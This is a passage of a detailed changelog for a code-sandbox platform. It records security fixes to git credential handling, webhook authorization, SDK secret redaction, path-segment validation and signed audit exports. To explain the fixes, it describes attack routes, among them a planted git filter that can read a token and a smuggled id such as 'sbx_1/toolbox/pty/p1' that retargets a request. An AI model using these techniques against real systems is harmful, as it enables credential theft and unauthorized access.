  - The pins and env names moved to the new module `src/sandfort/toolbox/git_hardening.py`. `docs/security.md` now lists what the binding refuses, what it pins, and what it does not cover. Not covered: code running during the call, the git binary and exec path, the system CA bundle, `filter.*` drivers during a pull (a filter command planted in the repository config, with an attributes file such as `.git/info/attributes`, runs during a credentialed pull and can read the token from the helper), env names that are not cleared (`GIT_SSL_CAINFO`, `GIT_DIR`), and a promisor remote on the bound host. The proxy variables are not in that list: the existing `-c http.proxy=` pin turns off every proxy for a credentialed call, also `https_proxy` from the environment. So a credentialed clone, push or pull on a sandbox with an `egress_allowlist` connects directly instead of through the egress proxy and most likely fails. That is older behavior, untested so far, and `docs/security.md` now says so. The OpenAPI and SDK descriptions name the gpg and command-running refusals, and they name the `filter.*` and promisor remote exceptions instead of saying that config written before the call cannot send the credential to another host.
  - Tests: `tests/test_toolbox_git_redteam_r110.py` and `tests/test_toolbox_git_siblings_r110.py` run real git against local servers through `tests/git_redteam_support.py` and skip without git.
  - Migration:
    - A credentialed pull now writes unsigned merge and rebase commits even when the repository sets `commit.gpgSign`.
    - A repository config with any `gpg.*` key, `pull.twohead`, `pull.octopus`, `branch.<x>.mergeOptions` or `remote.<x>.vcs` gets 422 on a credentialed push or pull. Remove the key or call without a credential.
    - Operator config passed through `GIT_CONFIG_COUNT` or `GIT_CONFIG_PARAMETERS`, a custom `GIT_EXEC_PATH` and `GIT_SSL_NO_VERIFY` no longer apply to credentialed calls.
    - Credentialed calls need an `env` program in the image (coreutils or busybox). A missing git behind it is still reported as `git_missing`.
    - No sandbox create field or env name rule changed.
    - The committed OpenAPI spec must be re-exported, because the push, pull and `remote_url` descriptions changed.
- B70 (code part 1). Every `/v1/webhooks` route now answers 403 `FORBIDDEN` to an API key that carries sandbox labels, with the message `webhook endpoints are org-wide, use an API key without sandbox labels`. Webhook endpoints and their deliveries are org-wide, and the dispatcher sends an endpoint the events of every sandbox in the org, so a key limited to some sandboxes by labels could before this change list, create, change, delete and redeliver them. The check is a dependency in `src/sandfort/api/routes/webhooks.py` that runs after the `webhooks:write` scope check, the same pattern as `GET /v1/audit-events` and `GET /v1/nodes`. Each refusal leaves one `request.denied` audit row (outcome `denied`, details `method`, `path`, `status` 403 and `error_code` `FORBIDDEN`), and a refused create or PATCH does no DNS lookup and writes no `webhook.*` row. A key without labels is not affected. No `webhooks:read` scope exists, and none is added here.
- B89. `PATCH /v1/webhooks/{id}` now checks a new `url` (SSRF guard and DNS lookup) before it opens the unit of work, as create already did. Before, the lookup, which can take up to 5.5 s, ran while a unit of work was open. The answers are the same (422 for a refused url, 503 `DNS_UNAVAILABLE` for a lookup that failed, and no `webhook.endpoint_updated` row in either case). One order changed: a refused url on an unknown or foreign endpoint id now answers 422 instead of 404. The 422 does not depend on the endpoint, so it reveals nothing about which ids exist. A valid url on a foreign id now costs one lookup before the 404.
- Migration: label-scoped API keys now get 403 on every `/v1/webhooks` route. Use a key without sandbox labels to manage webhook endpoints. Endpoints that a label-scoped key created earlier stay in place and keep receiving the events of the whole org. The creating key shows only in the `actor_id` of the `webhook.endpoint_created` audit row. `PATCH /v1/webhooks/{id}` with a refused url now answers 422 before it checks that the endpoint exists.
- Admin CLI, `set-quota`, `--scope` and a tenant-safe `create-org` default (B71, B80). `python -m sandfort.admin_cli set-quota` replaces an org's quota limits straight in the database from the host, with the same bounds as `PUT /v1/org/quota`, and writes one `quota.updated` audit row as `platform_admin` `sandfort-admin` in the same transaction, so a host operator no longer needs a standing platform-admin key in a tenant org. Like the PUT it replaces all four limits, a `--max-*` option left out becomes unlimited, and giving none is a usage error (exit 2). `create-key` and `create-org` take a repeatable `--scope`, for example `--scope audit:read` for a monitor key. Without it the key holds every scope, and an unknown scope is refused before any write with the wording of the API error. Migration note: `create-org` now mints a key that is not platform-admin unless you pass `--platform-admin`, because a platform-admin key passes the platform check on `PUT /v1/org/quota` and a tenant holding one could lift its own quota. Scripts that relied on the old default must add the flag. `bootstrap` is unchanged. New code lives in `src/sandfort/admin_keys_cli.py`, and `create_key` moved there from `admin_cli.py`, which is no longer over its previous length (802 lines, was 808). No API route, schema, SDK or OpenAPI change.
- Python SDK, B75 and B62. `TransportError` and `RequestTimedOut` no longer keep the `httpx` exception in `__cause__` or `__context__`. That exception held the request with the `Authorization` header (the API key) and the request body (a git credential, sandbox `env`, cell code), so code that walked the exception chain, or a reporter that rendered it, could read them. This covers the request calls, `open_stream`, the byte streams behind `fs.download_dir` and the snapshot export, and the log, build log, code-cell and audit export streams. The class name of the original error is in the new `cause_type` attribute of `TransportError` and `RequestTimedOut` (for example `ConnectError`, `ReadTimeout`, `ReadError`, `OSError`), and the message still names it. The pty connect error no longer keeps the `websockets` or OS exception in `__context__` either, because it can carry the url with `?token=`. Traceback frames still hold the request as local variables, so a reporter that captures local variables (for example Sentry with `include_local_variables`) can still see the key and the body. `sdk/python/README.md` says so in the Errors section.
- CLI. `sandfort login` with a key check (`send_key_check`) no longer keeps the `httpx` error, with its `Authorization` header, in the `__context__` of the `KeyCheckError`. `never_sent`, which decides `"source": "client"` in `--json` output, now reads `cause_type == "ConnectError"` and still accepts an `httpx.ConnectError` in `__cause__`. It reads `cause_type` with `getattr`, because the CLI requires `sandfort-sdk` without a version floor and an older SDK's `TransportError` has no such attribute: before that fix the error output itself failed with `AttributeError` on such an install.
- Python SDK, B96. The `httpx` requirement is now `httpx>=0.27,<1`. An install with `--pre` resolved `httpx` 1.0.dev6, which has no `httpx.HTTPError`, and `import sandfort_sdk` failed. The `websockets` requirement is now `websockets>=17.1`. The sync pty connect calls `connect(url, legacy=True, ...)`, and that parameter first exists in websockets 17.1. In 13.0 through 17.0 the sync `connect` passes the unknown keyword on to `socket.create_connection`, so `Pty.create()` on the sync client failed with a raw `TypeError`. `sdk/python/README.md` names both bounds and `cryptography`.
- Migration. Code that read `err.__cause__` to get the `httpx` exception should read `err.cause_type` instead. An older CLI wheel combined with this SDK loses `"source": "client"` for a refused connection in `--json` output, because the old `never_sent` reads `__cause__`. The other mix, this CLI with an older SDK, keeps `"source": "client"`, since the older SDK still chains the `httpx.ConnectError`. CLI and SDK ship under the same tag, so this only affects mixed installs.
- B73 (docs part). The webhook documentation now lists the event types the server really emits. Only `src/sandfort/services/events.py` publishes events, and it sends five types, all for sandboxes: `sandbox.created`, `sandbox.started`, `sandbox.stopped`, `sandbox.deleted` and `sandbox.error`. `docs/governance.md`, `docs/architecture.md`, `docs/audit-for-reviewers.md`, `docs/connect-guide.md` and the pilot copy of the guide no longer say that 13 types exist. They name the other eight types of the catalog in `src/sandfort/domain/events.py` as not emitted yet and say that a filter for one of them is accepted and matches nothing. They say that an auto stop arrives as `sandbox.stopped` with `stop_cause` `auto_stop` and that `sandbox.auto_stopped` is an audit action, not a webhook event. `docs/governance.md` also names the payload fields (`id`, `type`, `created_at` and `data` with `sandbox_id`, `state`, `reason`, `error_code` and `stop_cause`) and says that an endpoint whose filter is `*` or empty receives these events for every sandbox of the organization. `docs/architecture.md` no longer lists a test event or the `auto_stopped` event. The server part of B73, emitting the other types or refusing filters for them, is not in this round.
- B70 (docs line). `docs/governance.md` says that every `/v1/webhooks` route answers 403 to a key with `sandbox_labels`, even when it holds `webhooks:write`, and that the refusal is audited as `request.denied`, because an endpoint receives the events of every sandbox of the organization. The scope table of the connect guide says that `webhooks:write` is for an org-wide key only. These sentences describe the behavior added by the webhook scope change of this round.
- B78 (workaround). `docs/governance.md` has a subsection "Replacing a webhook secret". There is no route that rotates a secret and `PATCH /v1/webhooks/{id}` keeps the existing one, so the text gives the two-endpoint recipe. The second endpoint is created with the same `url` and `event_types` and with `enabled` false, so it receives nothing and cannot be auto-disabled (50 failed attempts in a row) before the receiver knows its secret. After the receiver accepts either signature the new endpoint is enabled with `PATCH`, and the receiver deduplicates on `webhook-id`. Before the old endpoint is deleted, `GET /v1/webhooks/{old}/deliveries?state=pending` must return nothing, because deleting an endpoint deletes its deliveries. The 8 minutes (default settings) are given as the usual wait with no backlog, not as an upper bound, because an endpoint sends one delivery at a time.
- B83. The connect guide and its pilot copy say in the Volumes section that any number of sandboxes can mount the same volume at once, each read-write, that every mount points at the same Docker volume with no copy and no locking, that two writers of one file race, that a test covers the `container` tier and that `gvisor` and `microvm` are not measured, and that a key without `sandbox_labels` can mount any volume of the organization read-write into sandboxes of any label scope. The `VolumeMountSpec` docstring and the `read_only` description in `src/sandfort/api/schemas/sandboxes.py` say the same in short, so the OpenAPI text changes. The committed spec is re-exported by the integration step. The test now pins the sentence that limits the claim to the `container` tier.
- B85 (guide part). The "Managing API keys" section of the connect guide and the pilot copy has "Rotating a key" and "A leaked key". There is no rotate call, so the text mints the replacement with an admin key that is not the old key and revokes the old key without `--cascade`. For a leaked key it uses `sandfort key revoke key_... --cascade`, `revoke_api_key(..., cascade=True)` and `DELETE /v1/api-keys/{id}?cascade=true`, and it points to `created_by` in `sandfort --json key list` and to `sandfort audit list --actor`. It says that a cascade revokes API keys only and tells the reader to undo what the audit events of the leaked key show: delete webhook endpoints (`webhook.endpoint_created`), stop or delete the sandbox named by a preview token (`sandbox.preview_token_created`, a token cannot be revoked and lasts up to 7 days), and reverse member changes and SCIM tokens.
- B80 (guide part). The connect guide and the pilot copy have a section "Mint a working key first". The key from the one-time link is the organization admin key with all 12 scopes. The section gives `sandfort key create agent` and `create_api_key` with the nine scopes an agent needs and says what the working key cannot do.
- B91. "Choosing an isolation tier" in the connect guide and the pilot copy points to "Contained, not hidden" on the isolation tiers page and says that a sandbox shows traces of its tier, including a `/dev/fuse` node on `gvisor` whose `mount` call is refused.
- Tests. `tests/test_client_docs_r110.py` pins these sentences. A guard test fails when the code emits more than the five types, so the docs move with the code.
- Tests: the load profile `tests/load/test_load_profile.py` now carries a `load` marker and is left out of the default `pytest` run, because it asserts p95 latencies and failed on a busy host with no code cause. Run it alone with `-m load`. The `docker` marker stays on it, so the unit job and the public export still deselect it, and the p95 limits are unchanged. A `-m` on the command line replaces the default, so driver runs use `-m "docker and not load"` (B58).
- Server dependency bound (B96, remainder). The root `pyproject.toml` requirement is now `httpx>=0.27,<1`, the same specifier as the SDK. `src/sandfort/auth/oidc.py`, `drivers/firecracker/agent_client.py`, `egress/policy_client.py`, `proxy/app.py` and `proxy/limits.py` use `httpx.HTTPError`, which a 1.0 pre-release does not have, so a `--pre` server install broke the same way as the SDK. `tests/test_sdk_httpx_bound_b96.py` now checks the root file too. The server's `websockets` requirement stays unbounded.
- Docs and spec of the integration step. `openapi/sandfort.v1.json` is re-exported (the `remote_url` field, the push and pull descriptions, the `VolumeMountSpec` text, and the webhook 403 sentences) and the HTTP operation count is unchanged. `README.md`, `AGENTS.md` and `scripts/export/AGENTS.public.md` name `-m "docker and not load"` for driver tests and `-m load` for the load profile. `docs/operations.md` and `docs/release.md` use `-m load` for the load profile and name `set-quota` and `--scope`. `docs/audit-for-reviewers.md` and `docs/governance.md` list `set-quota` among the host commands that write an audit row. The Python and TypeScript SDK webhook module texts, the TypeScript README, the connect guide and `docs/governance.md` now say that webhook routes need an org-wide key. `site/docs` is rebuilt.
- Migration notes for this round:
  - Credentialed git calls are stricter. A credentialed clone, push or pull compares the remote path exactly, refuses a repository config that sets url, proxy, transport, credential, include, gpg or program-running keys with 422, and does not recurse into submodules. A credentialed pull writes unsigned commits and no longer honors operator git config passed through `GIT_CONFIG*` environment variables.
  - Webhook routes answer 403 to label-scoped API keys. Use a key without sandbox labels. `PATCH /v1/webhooks/{id}` with a refused url answers 422 before it checks that the endpoint exists.
  - SDK dependency bounds: `httpx>=0.27,<1` and `websockets>=17.1` in the Python SDK, and `httpx>=0.27,<1` in the server. Read `err.cause_type` instead of `err.__cause__` on `TransportError` and `RequestTimedOut`.
  - The load profile carries the `load` marker and is deselected by default. Run it with `-m load`. Driver tests use `-m "docker and not load"`.
  - Admin CLI: new `set-quota`, a repeatable `--scope` on `create-key` and `create-org`, and `create-org` no longer mints a platform-admin key unless you pass `--platform-admin`.

#### Round 109 (after tag v0.1.0-beta.91, client report fixes, 2026-11-29)
- B59 (High, client report 2026-11-29). An audit export with any of `from`, `to`, `request_id` or `outcome` now gets a head marked `filtered: true` with `filters`, the values given as text, covered by the HMAC and the Ed25519 signature. Before, `src/sandfort/api/routes/audit.py` passed only `request_id` and `outcome` to the signer, so a `to` in the past cut the newest rows and still got a fresh, unmarked signature. A head over an export with no filter, and every operator `audit-export` head, now carries `unfiltered: true` instead, also covered by the HMAC and the signature. The new module `src/sandfort/services/audit_head_markers.py` parses both markers and refuses a head that carries both, a marker that is not `true`, or a marker without the content binding. `src/sandfort/services/audit_chain_head.py` goes from 437 to 408 lines.
- SDKs. Python `verify_export` and `client.audit.verify_export` (sync and async) and TypeScript `verifyExport` and `client.audit.verifyExport` return the signed `filters` and a new `unfiltered` field. The new keyword `require_unfiltered=True` (TypeScript `requireUnfiltered: true`) passes only a head marked `unfiltered`. A filtered head fails with reason `filtered_export` and a head with neither marker fails with reason `completeness_unknown`, both checked after the signature, the org and the file checks. It fails closed on purpose: a server before round 109 signed a `from` or `to` export with no marker, so the absence of `filtered` proves nothing. In the Python SDK `ExportVerification.filters` is a tuple of `(name, value)` pairs sorted by name, so every result goes through `dataclasses.asdict`, `copy.deepcopy` and `pickle`. Positional construction of `ExportVerification` still works.
- CLI. `sandfort audit verify-head --require-complete` maps to `require_unfiltered` and exits 3 with `filtered_export` or `completeness_unknown`. It cannot be combined with `--head-only`. A filtered export prints a note with its signed bounds that says the file is not the complete log. The success line names the `unfiltered` marker when the head carries it, and says that completeness is not known when the head carries neither marker. `--json` carries `filters` and `unfiltered`. The reason table moved to the new `cli/src/sandfort_cli/audit_verify_reasons.py`.
- Docs. `docs/audit-for-reviewers.md` and `docs/governance.md` say that any of the four filters marks an export `filtered`, that only an export marked `unfiltered` runs from the oldest row the server still holds to the newest row it read at `signed_at`, that a head from an older server carries no marker even when `from` or `to` cut it, and that a reviewer who needs the complete log takes a new export and runs `verify-head --require-complete`. `tests/test_audit_docs_window_r109.py` pins the whole sentences.
- B63 (Low). `docs/audit-for-reviewers.md` no longer says that the audit feed and evidence calls write no audit row. It now says that each export writes one `audit.exported` row and that a list or verify writes at most one `audit.read` row per key, route and hour (B94 adds that the limit is kept per server process).
- Migration. After the redeploy, a window export that verified as unfiltered reports `filtered` and its neighbour linkage is no longer checked. The b90 CLI note still names only `request_id` and `outcome`. Older SDKs verify the new heads, because the signature covers the whole head and they ignore the `unfiltered` field. Every export taken from a server before round 109 fails `--require-complete` with `completeness_unknown`. The JSON of `verify-head` gains the `unfiltered` key.
- Offline audit verifiers no longer accept another org's file without saying so (B60). The server signs the heads of every org with one platform-wide key, so a genuine export of org B also verifies under the key org A trusts. Only the org named in the signed head tells the two apart. New route `GET /v1/auth/whoami` returns `org_id`, the key id and the scopes of the calling key in the usual envelope. Any valid key can read it, an audit-only key included. It answers 401 without a key and writes no audit row (`src/sandfort/api/routes/whoami.py`). The spec now has 92 HTTP operations in 71 paths.
- `client.audit.verify_export` and `client.audit.verify_head` in the Python SDK, and `client.audit.verifyExport` and `client.audit.verifyHead` in the TypeScript SDK, now default the expected org to the caller's own org. They read it once per client from `GET /v1/auth/whoami`, so another org's genuine export fails with `expected_org_mismatch`. `expected_org_id=ANY_ORG` in Python and `anyOrg: true` in TypeScript check another org's file on purpose and make no request. A server from before round 109 answers the whoami request with 404, so pass the org id or the any-org option there.
- The free functions `verify_export` and `verify_head` (Python) and `verifyExport` and `verifyHead` (TypeScript) still check no org when given none, but they now warn. Python emits `UnboundOrgWarning`, a `UserWarning` subclass. TypeScript emits a `DeprecationWarning` with code `SANDFORT_UNBOUND_ORG`. sandfort-sdk 0.2.0 and `@sandfort/sdk` 0.3.0 will require the org.
- In the TypeScript SDK an `expectedOrgId` that is not a non-empty text, `null` included, and an `anyOrg` that is not a boolean now throw `ValidationError` before any request. Before this change a `null` org from a plain JS caller was read as "any org", and another org's export verified without a check or a warning. Internally the "any org" choice is now a private symbol, so a stray `null` cannot turn the org check off in `checkHead` or `exportResult`.
- A signed, dated head without a content binding (`row_count`, `first_row_id` and `export_sha256` missing, as beta.65 and beta.66 servers wrote) now fails with the new reason `not_content_bound` by default. `require_content_bound=False` in Python, `requireContentBound: false` in TypeScript and `--allow-legacy-head` on the CLI accept it and apply the legacy checks.
- `sandfort audit verify-head` without `--expect-org` prints a deprecation note on stderr. `--any-org` checks another org on purpose and silences the note. `sandfort audit verify` asks the server to walk the chain (`GET /v1/audit-events/verify`), reads no file and has neither option, so it prints no org note. A legacy unbound head exits 3 unless `--allow-legacy-head` is given.
- Migration: cross-org checks pass the org id, or `ANY_ORG` (Python), `anyOrg: true` (TypeScript) or `--any-org` (CLI). Archived exports from beta.65 or beta.66 need `require_content_bound=False`, `requireContentBound: false` or `--allow-legacy-head`. The platform-wide signing key is unchanged.
- B61 step 1, snapshot field spec text: the OpenAPI description of the `snapshot` field on sandbox create now says what the create path does with a value. A value without the `snap_` prefix that matches no snapshot name visible to the key, including the name of a deleted snapshot or a mistyped name, is not refused at create. It is pulled as an image reference, and the create job fails as `image_not_found` when no such image exists. A `snap_` id that matches no visible snapshot is refused at create with 404. An image ID or a reserved repository reference is refused with 422. `SANDFORT_ALLOWED_REGISTRIES`, when set, limits the registries an image reference may name (422 at create otherwise), and when it is empty any registry is allowed. No behaviour change. The text lives in `src/sandfort/api/schemas/snapshot_field.py` (the schema file `sandboxes.py` is already over the file size ceiling), `openapi/sandfort.v1.json` is regenerated, and `tests/test_create_from_snapshot_name_r31.py` compares the description sentence by sentence in the app and in the exported file. The same file pins the documented behaviour through the API: the name of a deleted snapshot stays an image reference (201), a deleted or mistyped `snap_` id is 404, an image-ID shaped value is 422, and an unmatched name is 422 when the registry allowlist excludes Docker Hub. The site copy of the spec (`site/docs/openapi.json` and its sha256 sidecar) is regenerated from the new spec in the same round.
- B65, `Cache-Control: no-store` on JSON answers: `apply_security_headers` in `src/sandfort/api/security_headers.py` now sets `Cache-Control: no-store` with `setdefault` in the same branch that applies the Content-Security-Policy, so every JSON or empty-bodied answer carries it, including the 401 and 404 error envelopes, `GET /v1/status` and `/healthz`. A value a route set is never overwritten, so the audit export keeps `no-store`, the event streams keep `no-cache` and the docs init script keeps `public, max-age=3600`. Streamed non-JSON answers (event streams, HTML pages, plain text) get no `Cache-Control` from the middleware. The preview proxy is a separate app and is not affected. Tests first in `tests/test_security_headers_r31.py` (9 new tests, 4 failed before the change with a missing header, 22 pass after).
- B62 (Python SDK PTY connect pinning). `connect_url` in `sdk/python/src/sandfort_sdk/pty.py` now takes the scheme and host from the client base url (`http` dials `ws`, `https` dials `wss`) and only the path from the create reply, because that path can carry a proxy `root_path`. A reply naming another host, another port or plain `ws://` no longer moves the single-use connect token off the origin the API key already goes to. A path other than `/v1/sandboxes/{id}/toolbox/pty/{pty_id}/connect` (with any prefix) raises `TransportError` before anything is dialed. The websocket calls now get a `TokenRedactingLogger` (new `_ws_log.py`, masking helper in new `_redact.py`) that replaces the token value with `***` in the `websockets.client` records, so the DEBUG request line no longer holds it, and the module docstring now says so. `connect_url` has a new signature (`base_url`, `sandbox_id` and `pty_id` are required), it is not exported from the package. `tests/test_sdk_toolbox.py` pins foreign host, foreign port, `ws://` over an https base, root path, foreign path without dialing, and a caplog test against a real local websocket server for both clients. TypeScript was already safe and is not changed.
- B64 (Python SDK `PreviewInfo` repr). `PreviewInfo` keeps its frozen slots dataclass shape but has its own `__repr__`: port and expiry stay, `token` shows as `***`, and the token is masked in `url` and `browser_url` wherever it appears (raw, url-encoded, and any `...token=` query or fragment value). The real values stay readable as attributes. Tests are in `tests/test_preview_browser_url_r103.py`.
- B66 (Python SDK path segments). `segment()` in `_requests.py` now raises `ValueError` for a blank value, `.` and `..`, and `sandbox_path` goes through it. httpx drops dot segments, so before this an id of `..` retargeted a request to another route of the same API under the same credentials. The new `tests/test_sdk_path_segments_r109.py` runs every client, volume, snapshot, webhook, member, toolbox, pty, code context and sandbox handle method that puts an id in a path, sync and async, with `''`, `'   '`, `'.'` and `'..'`, and expects `ValueError` and zero requests. `Client.get(ref)` is not in the table because a ref without the `sbx_` prefix is a sandbox name and is looked up in the list. `deletable_session_path` keeps working.
- B27 additional, phase 1 of the refusal (Python SDK, non-breaking). `Client` and `AsyncClient` accept the keyword `allow_insecure_http=True`, which declares that an `http://` base url to a non-loopback host is intended and silences `InsecureBaseUrlWarning`. Without it the warning text now names `allow_insecure_http` and says that a later minor release will refuse such a url. Nothing is refused yet. Phase 2 in sandfort-sdk 0.2.0 refuses a non-loopback http base url unless `allow_insecure_http=True` is passed, and the CLI gets `login --allow-insecure-http`. Self-hosters on a private http network should add the flag during phase 1. The CLI has no flag yet, so its warning text points at a keyword the CLI user cannot pass until phase 2.
- TypeScript SDK (`@sandfort/sdk`), client report 2026-11-29 fixes, three changes, none of them breaking for ids the server issues.
  - B64: the result of `mintPreviewToken` no longer prints its token. `util.inspect` and `JSON.stringify` show `***` in place of the token and its encoded form inside `url` and `browserUrl`, with host and path kept. The `url` and `browserUrl` properties still return the real values. Implemented with a `Symbol.for('nodejs.util.inspect.custom')` method and `toJSON` next to the existing hidden-secret helper in `sandbox-ops.ts` (`sdk/typescript/tests/secrets-hidden.test.ts`).
  - B66: every method that puts an id into a url path now checks it first with `requirePathSegment` in `validation.ts` (sandbox, volume, snapshot, snapshot export, image build logs, pty, webhook endpoint and delivery, session, command, code context and api key ids). A blank id, `.`, `..`, or an id that contains `/` or `\` throws `ValidationError` and sends no request. The slash rule exists because the server percent-decodes the path before it routes, so an encoded `%2F` still reached another route of the same API: `deleteSandbox('sbx_1/toolbox/pty/p1')` addressed a pty, and a session or code context could be reached the same way under the same credentials. Server ids never contain `/` or `\`. Other reserved characters such as `?`, `#`, `%` and a space are still sent, percent-encoded as one segment. `sdk/typescript/tests/path-segments.test.ts` covers every call site with zero fetch calls expected. The older encoding tests now use an id with `?` instead of `/`.
  - B44 phase 1 (non-breaking): a client built with `allowInsecureHttp: true` and a remote `http://` `baseUrl` emits no `SANDFORT_INSECURE_BASE_URL` warning. Without the option the warning text names `allowInsecureHttp` and says that a later minor release refuses such a url. Nothing throws yet. Phase 2, in `@sandfort/sdk` 0.3.0, refuses a remote `http://` `baseUrl` unless `allowInsecureHttp: true` is set. Loopback urls are unaffected.
  - The Python SDK `segment()` in `_requests.py` had the same exposure and now has the same rule, see the Python SDK slash bullet at the end of this section.
- Client documentation fixes from the 2026-11-29 report (docs and tests only, no product code). `docs/isolation-tiers.md` and the connect guide now say that on `gvisor` the cgroup file `/sys/fs/cgroup/pids/pids.max` reads `max` and the guest cap is the `nproc` rlimit of 512 per uid (`ulimit -u`), that `nproc` counts threads, that a light fork loop fails with `EAGAIN` near 509 children, that a loop of full bash or python copies can fail with `ENOMEM` or stop the sandbox before 512 processes (the cause, the 512 MiB memory default or the host process limit, is marked as not measured), that exec also gets `EAGAIN` while the cap is full, and that stop and start or reset recovers. The connect guide documents the export trailer (`audit_head` for a keyed non-empty export, `export_summary` otherwise, `filtered: true` for any of `from`, `to`, `request_id` or `outcome`), that a filtered export is not the complete log and `verify-head` exits 0 on it, `--require-complete` (SDK `require_unfiltered=True`, TypeScript `requireUnfiltered: true`) with the reason `filtered_export`, and that a server older than this round marked only `request_id` and `outcome` exports, so a head without `filtered` from `v0.1.0-beta.91` or older does not prove the export had no `from` or `to`. It also documents that a preview token goes only over https and that `browser_url` hands it over in a fragment, that a create `snapshot` value matching no visible snapshot is pulled as an image reference (`image_not_found`, limited by `SANDFORT_ALLOWED_REGISTRIES`), and that JSON and empty answers carry `Cache-Control: no-store` unless the route sets its own value. `docs/operations.md` lists every `GET /v1/status` field, says the endpoint is public by design, and now names all four export filters in the trailer paragraph and in the export verification step. The pilot guide mirrors the sections it already copies. `tests/test_client_docs_r109.py` pins the sentences, each trailer sentence together with its type name, and the stale wording in the guides and the runbook. `tests/test_status_schema_r63.py` checks every `StatusResponse` field appears in the Status section of the runbook. `tests/test_docker_process_cap_tiers_b14.py` prints the v1 path and `ulimit -u`, and has two docker-marked `gvisor` cases (bash fork bomb, python `os.fork` loop at 512 MiB) that skip without `runsc`.
- Test check of round 109: 16 hand mutants over the new audit, org, PTY, preview, path segment and
  cache-control code, 13 killed. The three survivors are closed by four new assertions: the CLI keeps
  a genuine export of another org passing with the stderr note when neither `--expect-org` nor
  `--any-org` is given (`tests/test_cli_audit_org_r82.py`), and a whoami answer without `org_id` or
  with an empty one is an `InvalidResponseError` in both SDKs (`tests/test_sdk_audit_strict_r109.py`,
  `sdk/typescript/tests/audit-strict.test.ts`).
- B94 (console audit note). The note under the audit table on `/console` said that a successful list, verify or export of audit events writes no audit row. Since round 108 a list or a verify writes at most one `audit.read` row per key, route and hour, and each export writes one `audit.exported` row (`src/sandfort/services/audit_reads.py`). The hourly limit is kept in memory by each server process, so a restart or several `api` processes can write more rows. `AUDIT_BODY` in `src/sandfort/api/console_audit.py` now says that, including the per process limit. `NOTE_1` in `tests/test_console_audit.py` is built from `AUDIT_READ_ACTION`, `AUDIT_EXPORTED_ACTION` and `READ_COALESCE_WINDOW`, and a new test pins the action names and the one hour window, so a change to either fails the test. `docs/audit-for-reviewers.md` said only "the list" for `audit.read`, so it now says "a list or verify" and "per key, route and hour". The regenerated `site/docs/audit-reviewers.html` follows. A search of `src/`, `docs/`, `site/docs/`, `marketing/pilot/` and `sdk/` found no other claim of this kind. The test came first: `NOTE_1` in `tests/test_console_audit.py` was changed and failed (1 failed, 45 passed) before the note was fixed (46 pass after). `tests/test_audit_docs_window_r109.py` pins the new reviewer guide sentence.
- B66 (Python SDK slash ids). `segment()` in `sdk/python/src/sandfort_sdk/_requests.py` now raises `InvalidPathSegment` for a value that holds `/` or `\`, with the same message family as for a blank value, `.` and `..`, so the Python SDK matches `requirePathSegment` in the TypeScript SDK. Every caller of `segment()` and `sandbox_path()` passes a server id (sandbox, volume, snapshot, image build, api key, member, webhook endpoint and delivery, session, command, pty and code context ids), so the rule is applied in `segment()` itself and not per call site. The CLI and `mcp_server/` call no `segment()` of their own. Snapshot and volume names that can hold a slash are never put in a path: the snapshot routes take ids only and the CLI resolves a volume name to an id first. `tests/test_sdk_path_segments_r109.py` now has `a/b` and `a\b` in `BAD_VALUES`, so every id method of both clients is checked to refuse them with zero requests (358 failed before the change, 1080 pass after). The two older tests that expected an encoded slash (`tests/test_sdk_egress_r86b.py`, `tests/test_sdk_webhooks_r60.py`) now use an id with a space for the encoding case and assert the refusal for a slash. `tests/test_cli_r53e.py` mocked a hostile session id that held a url with slashes, which the SDK now refuses before the next request, so the `cmd start` case keeps the terminal sequences and drops the url from that one id. The refusal is not a bare `ValueError` any more. `InvalidPathSegment` (new in `sandfort_sdk.exceptions`, exported from `sandfort_sdk`) is both a `SandfortSDKError` and a `ValueError`, so code that caught `ValueError` keeps working and the CLI and the MCP tools, which catch `SandfortSDKError`, report it as one `error: ...` line. Before this a typed id such as `sandfort sandbox get sbx_a/b` printed a Rich traceback. The message does not repeat the refused id. In `--json` mode the error carries `"source": "client"` because `never_sent` in `cli/src/sandfort_cli/output.py` counts it as a failure before any request. `tests/test_path_segment_errors_r109.py` pins the type, the CLI text and json forms (`sandbox get`, `snapshot rm`, and a hostile server session id in `cmd start`, which exits 125) and five MCP tools (11 failed before the change, 11 pass after).
- B59 docs. The export trailer bullet of `audit_head` in `docs/connect-guide.md` and `marketing/pilot/beta-connect-guide.md` now says that a head with no filter carries a signed `unfiltered: true` and that `--require-complete` (`require_unfiltered`, `requireUnfiltered`) accepts only that. `tests/test_client_docs_r109.py` pins the sentence in both guides, and `site/docs/guide.html` is regenerated with `scripts/build_docs_site.py`.
- Release prep, versions. `@sandfort/sdk` goes from 0.2.3 to 0.2.4 in `sdk/typescript/package.json`, `package-lock.json` and `src/version.ts`, and `tests/test_ts_sdk_version.py` moves `PUBLISHED` to 0.2.3 and `EXPECTED` to 0.2.4. `sandfort-mcp` goes from 0.1.1 to 0.1.2 in `mcp_server/pyproject.toml` and in both version fields of `server.json`, because the MCP code changed after 0.1.1 (the briefing tool of round 107, the `egress_tls_hosts` option of round 108, and the split into `sandfort_mcp_*.py` modules). `tests/test_mcp_server_r92.py` now expects 0.1.2. The 0.1.2 server imports `EgressTlsRule` from `sandfort_sdk` at module level, and that class first shipped after tag `v0.1.0-beta.91` (round 108), so the dependency floor of `sandfort-mcp` moves from `sandfort-sdk>=0.1.0b82` to `sandfort-sdk>=0.1.0b92`. The wheel `0.1.0b91` has neither `EgressTlsRule` nor `sandfort_sdk.briefing`, and a server installed against it fails on import. `sandfort-sdk` 0.1.0b92 must be published before `sandfort-mcp` 0.1.2, and `test_sdk_floor_holds_the_release_that_has_egress_tls_rule` pins the floor. `sandfort-mcp` 0.1.2 has 17 tools (`get_sandbox_briefing` is the new one) and the tool count in `README.md`, the connect guide, the pilot guide, the runbook, the `sandfort-sandbox` skill, `context/positioning.md` and `context/external-services.md` says so. The Python `sandfort-sdk`, `sandfort-cli` and server versions come from the git tag and are not changed.
- Counts. `GET /v1/auth/whoami` brings the exported `openapi/sandfort.v1.json` to 92 HTTP operations on 71 paths (counted 2026-11-29 on HEAD 7432d56b with a script over the `get`, `post`, `put`, `patch`, `delete` and `head` keys under `paths`). `README.md`, `site/index.html` (the ledger line, the API line and the measurement note), `site/run-ai-code-on-your-own-hosts.html`, `context/metrics-snapshot.md`, `context/positioning.md`, `context/external-services.md`, `marketing/pilot/pilot-pitch.md` and the launch drafts under `marketing/launch/drafts/` state the new total, and `tests/test_site_spec_copy_r103.py` now compares the count on both landing pages with the spec. Historical mentions of 91 and 70 stay where they describe an earlier round.
